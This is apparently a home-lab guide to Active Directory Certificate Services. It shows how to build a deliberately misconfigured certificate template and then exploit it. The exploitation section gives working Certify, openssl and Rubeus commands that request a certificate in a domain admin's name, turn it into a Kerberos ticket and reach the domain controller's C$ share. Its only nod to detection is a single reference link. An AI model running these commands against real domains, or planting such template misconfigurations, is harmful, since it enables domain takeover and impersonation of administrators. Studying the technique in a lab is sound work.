<details><summary>Setting up AD CS</summary>

1) Setup a Windows Server  

2) Launch Server Manager > click Manage > Add roles or features > Active Directory Certificate and Services > tick AT LEAST Certificate Authority > proceed with installation  

</details>

  
<details><summary>Creating a vulnerable certificate template</summary>

1) Launch Certification Authority app    


2) Right click Certificate Template > click Manage  


3) In Certificate Template Console, right click RAS and IAS server template (or any template you want) > click Duplicate  


4) Click General > fill in your vulnerable template name  


5) Click Security > click Authenticated User > assign vulnerable permissions (e.g. Full Control)  


6) Click Subject Name > click Supply in the request > click OK  


7) Click Extensions > ensure Client Authentication is assigned  


8) Click OK, go back to Certification Authority application.  
  
Right click Certificate Template > mouse over New > click Certificate Template to Issue  


  
9) Select your template and click OK  

  
10) Use [certify](https://github.com/GhostPack/Certify) or [certipy](https://github.com/ly4k/Certipy) to verify that vulnerable template has been successfully published.  

  
</details>


<details><summary>Attacking AD CS with vulnerable cert template</summary>

1. Look for vulnerable Certificate Templates    
`certify.exe find /vulnerable`  


2. Obtain a certificate to authenticate as the Domain Admin  

`certify.exe request /ca:"domain\domainController" /template:"VulnerableTemplate" /altname:<domainAdminUserName>`  


3. Copy out the certificate from ---BEGIN RSA KEY--- to ---END CERTIFICATE--- out to Kali and perform the following actions:    
`nano cert.pem`  
`Paste certificate details into nano`  
`Ctrl + X > Y > Enter`  
`openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx`  
  
**When prompted twice for password, do not supply any. Just press enter twice.**
  
  
4. Copy out cert.pfx from Kali to the Attacker Machine  
  
  
5. Get TGT using the certificate, then pass the ticket, all using Rubeus

`rubeus.exe asktgt /user:<domainAdminUserName> /certificate:cert.pfx /ptt`
  
  
6. Verify access to Domain Controller's C$ folder
  
`dir \\domainController\C$`  
  

7. Clean up on attacker PC using the following actions:  
`klist purge`  
`Sign out of account, then sign back in again`

</details>

<details><summary>Detecting AD CS Attacks</summary>


**References:**  
  
https://assets.crowdstrike.com/is/content/crowdstrikeinc/investigating-active-directory-certificate-abusepdf
  
</details>